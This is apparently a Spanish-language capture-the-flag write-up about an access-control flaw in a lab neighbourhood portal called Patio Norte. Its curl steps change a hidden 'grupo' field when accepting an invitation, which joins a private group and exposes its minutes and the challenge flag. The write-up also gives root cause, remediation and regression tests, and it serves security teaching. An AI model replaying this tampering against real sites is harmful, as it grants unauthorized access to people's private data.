# Entrar a un grupo ajeno cambiando el campo `grupo`: Patio Norte

**Flag:** VDP{p4t10_4c74_gru90}

**Resumen**

Patio Norte reparte el acceso a sus grupos por invitaciones: la coordinación de un grupo emite un código, el vecino lo abre desde «Mi patio» y al aceptarlo queda como integrante de ese grupo. El formulario de aceptación (`POST /invitaciones/{codigo}/aceptar`) incluye un campo oculto `grupo` con el id del grupo de la invitación, pero el servidor confía en ese valor enviado por el cliente para crear la membresía en lugar de usar el grupo guardado en la invitación. Con la cuenta de vecino `camila.redondo@correo.test`, la invitación `PN-4K2C` es para **Huerta comunal** (`grp-huerta`); enviando esa misma aceptación con `grupo=grp-junta` el servidor responde `302` a `/grupos/grp-junta`, da de alta a Camila como `Integrante` y muestra el acta privada de la **Junta de vecinos Patio Norte**, que contiene la bandera en «Reserva para el arreglo del patio»: `VDP{p4t10_4c74_gru90}`. Antes de manipular el campo, el mismo `GET /grupos/grp-junta` mostraba «Contenido reservado a integrantes» y ninguna acta.

**Pasos para reproducir**

Base: `https://<host>` (la dirección de la copia que aparece en «Tu máquina» al prender la máquina del Reto 4). Se usa una de las cuentas de vecino publicadas en la ficha (`<correo-demo>` / `<clave-demo>`), con su propio cookie jar y su token CSRF de sesión. Los ids de todos los grupos son públicos en `GET /grupos` (`grp-ciclovia`, `grp-huerta`, `grp-ceramica`, `grp-coro` y `grp-junta`).

1. Abrir sesión en el portal. Primero se pide el formulario para obtener el `csrf_token` y después se envía el `POST` con ese token:

   ```
   curl -sS -c cookies.txt -b cookies.txt 'https://<host>/ingreso' -o ingreso.html
   CSRF=$(python3 -c "import re;print(re.search(r'name=\"csrf_token\" value=\"([^\"]+)\"',open('ingreso.html').read()).group(1))")

   curl -sS -i -c cookies.txt -b cookies.txt -X POST 'https://<host>/ingreso' \
     --data-urlencode "csrf_token=$CSRF" \
     --data-urlencode 'correo=<correo-demo>' \
     --data-urlencode 'clave=<clave-demo>'
   ```

   Respuesta:

   ```
   HTTP/2 302
   location: /panel
   ```

   `GET /panel` (`200`) muestra «Hola, Camila», su grupo **Ciclovía del barrio** como `Integrante` y una invitación pendiente a **Huerta comunal** con código `PN-4K2C` (`/invitaciones/PN-4K2C`). La junta no aparece en «Mis grupos».

2. Abrir la invitación legítima `GET /invitaciones/PN-4K2C` (`200`). La página dice:

   - «Invitación PN-4K2C» y «Rosa Elena Meza te invita a **Huerta comunal**.»
   - «Para camila.redondo@correo.test»; emitida el 2026-12-05.
   - El formulario de aceptación trae **dos campos ocultos**, el token CSRF y el id del grupo destino:

   ```html
   <form method="post" action="/invitaciones/PN-4K2C/aceptar">
     <input type="hidden" name="csrf_token" value="ZeKs…lvZY" />
     <input type="hidden" name="grupo"
            value="grp-huerta" />
     <div class="formulario-pie">
       <button class="boton primario" type="submit">Aceptar la invitación</button>
       <a class="boton suave" href="/panel">Ahora no</a>
     </div>
   </form>
   ```

   El valor original de `grupo` es `grp-huerta` (Huerta comunal), que es el grupo al que Rosa Elena Meza invitó a Camila.

3. Comprobar el estado inicial de la junta, que es un grupo reservado a integrantes (`GET /grupos/grp-junta`):

   ```
   curl -sS -b cookies.txt 'https://<host>/grupos/grp-junta'
   ```

   Responde `200`, pero la sección principal dice «Contenido reservado a integrantes»: «El acta de la última reunión, el muro y la lista de integrantes se leen solo desde adentro del grupo. Si la coordinación te invitó, abre tu invitación desde «Mi patio».». No hay acta ni bandera (`VDP{...}` no aparece en la respuesta).

4. Manipular el campo `grupo` en la aceptación. Se conserva el `csrf_token` de la sesión extraído de `/invitaciones/PN-4K2C` y se cambia únicamente `grupo` por `grp-junta`:

   ```
   CSRF_INV=$(python3 -c "import re;t=open('invitacion.html').read();print(re.search(r'/invitaciones/PN-4K2C/aceptar.*?name=\"csrf_token\" value=\"([^\"]+)\"',t,re.S).group(1))")

   curl -sS -i -b cookies.txt -X POST 'https://<host>/invitaciones/PN-4K2C/aceptar' \
     --data-urlencode "csrf_token=$CSRF_INV" \
     --data-urlencode 'grupo=grp-junta'
   ```

   Respuesta:

   ```
   HTTP/2 302
   location: /grupos/grp-junta
   ```

   El servidor acepta la invitación de Huerta pero crea la membresía en el grupo indicado en el cuerpo (`grp-junta`), no en `grp-huerta`.

5. Consultar el grupo de la junta con la sesión de Camila:

   ```
   curl -sS -b cookies.txt 'https://<host>/grupos/grp-junta'
   ```

   Respuesta `200`: la cabecera del grupo muestra la etiqueta `Integrante`, se desbloquea el acta y aparece Camila en la lista de miembros. Fragmento de lo que devuelve la página:

   ```text
   Junta de vecinos Patio Norte · Solo integrantes · Integrante
   Acta · Reunión de diciembre
   Reunión del 2026-12-03
   Arreglo de la reja norte
     Se aprueba arreglar la reja del costado norte. Cotización de la ferretería del barrio
     por $1.840.000, mano de obra incluida.
   Reserva para el arreglo del patio
     VDP{p4t10_4c74_gru90}
   Próxima reunión
     Miércoles 7 de enero, 6:30 p. m., salón 2.
   Integrantes (6)
     Rosa Elena Meza — Coordinación
     Álvaro Pineda Ruiz — Integrante
     Marta Cepeda Lozano — Integrante
     Nubia Zambrano Ospina — Integrante
     Wilson Orozco Pérez — Integrante
     Camila Redondo Villalba — Integrante
   ```

   El acta de la junta contiene la bandera: **`VDP{p4t10_4c74_gru90}`**. Además, `GET /panel` ahora lista en «Mis grupos» tanto **Ciclovía del barrio** como **Junta de vecinos Patio Norte**, ambas como `Integrante` (no así Huerta comunal, lo que confirma que la membresía se creó para el grupo manipulado y no para el grupo de la invitación). La respuesta `POST .../aceptar` ya redirigía con `location: /grupos/grp-junta`.

6. Controles y alcance: el `GET /grupos/grp-junta` previo al paso 4 mostraba contenido reservado y ninguna acta; la página pública `GET /grupos` sí expone los enlaces `/grupos/grp-*`, así que el id del grupo objetivo no se adivina. No se necesitó fuerza bruta, ni credenciales de la coordinación, ni invitar a la junta; se usó una sola invitación legítima de la propia cuenta. No se tocaron otros grupos, no se publicó en el muro y no se usó ningún panel de administración. El único efecto de estado fue la membresía indebida en `grp-junta` dentro de la copia del reto (se revierte apagando y prendiendo la máquina).

**Causa raíz**

En el manejador de `POST /invitaciones/{codigo}/aceptar`, la invitación se identifica por el `codigo` (`PN-4K2C`) y se valida el CSRF y la sesión, pero para asignar la membresía el servidor toma el id del grupo del parámetro `grupo` del cuerpo en lugar del grupo que la invitación tiene registrado en el servidor. La vista ya entrega ese parámetro como campo oculto (`<input type="hidden" name="grupo" value="grp-huerta">`), de modo que cualquier cliente puede cambiarlo con las herramientas de desarrollo o un proxy y pedir la aceptación para otro grupo existente (`grp-junta`). No hay una comprobación de que el `grupo` recibido coincida con el `grupo` de la invitación ni una derivación del destino desde el registro de la invitación. Es una manipulación de parámetro controlado por el cliente / IDOR en la creación de la membresía (CWE-472 y CWE-639): el control de acceso de los grupos —«el acta y el muro se leen solo desde adentro»— se apoya en que solo las invitaciones creen filas de integrante, y esa puerta acepta el grupo que elija el cliente.

El proceso de aceptación debería ser una operación sobre la invitación (código → grupo y destinatario inmutables en servidor); al confiar en un campo del cuerpo para el destino, la invitación legítima de un grupo abierto se convierte en llave de cualquier grupo reservado.

**Impacto**

Cualquier vecino registrado con una sola invitación válida a cualquier grupo abierto (o una invitación propia creada para un grupo de prueba, si la coordinación se la emite) puede unirse al grupo que quiera, incluida la **Junta de vecinos Patio Norte**, un grupo «Solo integrantes». Con una petición manipulada obtiene acceso de `Integrante` al acta privada de la junta —aquí se leyeron las decisiones de obras, el presupuesto de la reja norte ($1.840.000) y la reserva de control con la bandera—, a la lista de integrantes con sus roles, al muro y a la capacidad de escribir en él. Esto rompe la regla del patio («el acta y el muro de un grupo se leen solo desde adentro del grupo», y las actas de la junta son solo para integrantes) y el modelo de invitación: no hace falta que la coordinación de la junta invite al atacante. En un caso real permite espiar y participar en las decisiones y el presupuesto de la casa de encuentro, suplantar la voz de un integrante en el muro y acceder a datos de los vecinos; el efecto aquí es sobre la copia del reto y no se comprobó escritura ni acceso a otros grupos fuera de la junta.

**Remediación sugerida**

1. **Derivar el grupo de la invitación, no del cliente**: en el manejador de `POST /invitaciones/{codigo}/aceptar`, cargar la invitación por su código y crear la membresía usando `invitacion.grupo_id` (y el destinatario `invitacion.para`). Ignorar por completo cualquier campo `grupo` del cuerpo; si se mantiene por compatibilidad con algún cliente antiguo, rechazar con `400`/`422` cuando `grupo` no coincida con el de la invitación y nunca usarlo para decidir el destino. Eliminar el `<input type="hidden" name="grupo">` de la plantilla.
2. **Hacer la aceptación atómica y de un solo uso**: validar en servidor que la invitación existe, está vigente, no fue aceptada ni retirada y corresponde al correo de la sesión (`invitacion.para == sesion.correo`); dentro de una transacción marcar la invitación como aceptada (`UPDATE ... WHERE aceptada_en IS NULL`) e insertar la única fila de membresía para `invitacion.grupo_id`. Mantener la validación CSRF que ya existe.
3. **Centralizar el alta de membresías**: que solo el flujo de invitación/coordinación pueda escribir en la tabla de integrantes, con una función de dominio que reciba la invitación (no un id de grupo arbitrario) y registre la procedencia. Evitar asignación masiva de campos desde el formulario; usar listas blancas. Mantener una comprobación única de pertenencia (`es_integrante(sesion, grupo)`) para actas, muro y listado de integrantes.
4. **Pruebas de regresión**: (a) aceptar la invitación de Huerta con el cuerpo manipulado `grupo=grp-junta` → `400`/`422` (o éxito solo en `grp-huerta`), sin nueva membresía en la junta y con `GET /grupos/grp-junta` aún mostrando «Contenido reservado a integrantes» y sin acta; (b) aceptar la invitación sin tocar el campo → alta únicamente en `grp-huerta`; (c) aceptar dos veces la misma invitación → rechazo; (d) aceptar una invitación emitida para otro correo → `403`; (e) intentar con `grupo` inventado/otro id → rechazo o, a lo sumo, alta en el grupo de la invitación; (f) comprobar que el acta privada y la lista de integrantes solo se sirven a miembros; (g) revisar que la invitación y la membresía se registren con el grupo correcto en auditoría.
5. **Revisión de datos**: en un despliegue real, revisar las membresías creadas por aceptaciones de invitación (origen y grupo esperado) y eliminar altas que no correspondan al grupo de la invitación; revisar publicaciones del muro que hayan podido hacerse con esos accesos.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 4, «Grupo ajeno: Patio Norte»; ficha del reto (cuentas de vecino y reglas del portal).
- Portal Patio Norte: `GET /ingreso`, `POST /ingreso` (302 a `/panel`), `GET /panel`, `GET /grupos`, `GET /invitaciones/PN-4K2C`, `POST /invitaciones/PN-4K2C/aceptar`, `GET /grupos/grp-junta`; campo oculto `grupo` en el formulario de aceptación.
- Evidencia reproducible: `GET /invitaciones/PN-4K2C` → `200` con «Rosa Elena Meza te invita a Huerta comunal» y `<input type="hidden" name="grupo" value="grp-huerta">`; `GET /grupos/grp-junta` antes → `200` con «Contenido reservado a integrantes» y sin `VDP{...}`; `POST /invitaciones/PN-4K2C/aceptar` con `csrf_token` y `grupo=grp-junta` → `HTTP/2 302`, `location: /grupos/grp-junta`; `GET /grupos/grp-junta` después → `200` con etiqueta `Integrante`, «Acta · Reunión de diciembre», «Reunión del 2026-12-03», «Arreglo de la reja norte», «Reserva para el arreglo del patio» = `VDP{p4t10_4c74_gru90}` e «Integrantes (6)» con Camila Redondo Villalba; `GET /panel` → Junta de vecinos Patio Norte en «Mis grupos» como `Integrante`.
- OWASP Top 10 2021 A01:2021 – Broken Access Control: https://owasp.org/Top10/A01_2021-Broken_Access_Control/ · CWE-639 Authorization Bypass Through User-Controlled Key: https://cwe.mitre.org/data/definitions/639.html · CWE-472 External Control of Assumed-Immutable Web Parameter: https://cwe.mitre.org/data/definitions/472.html
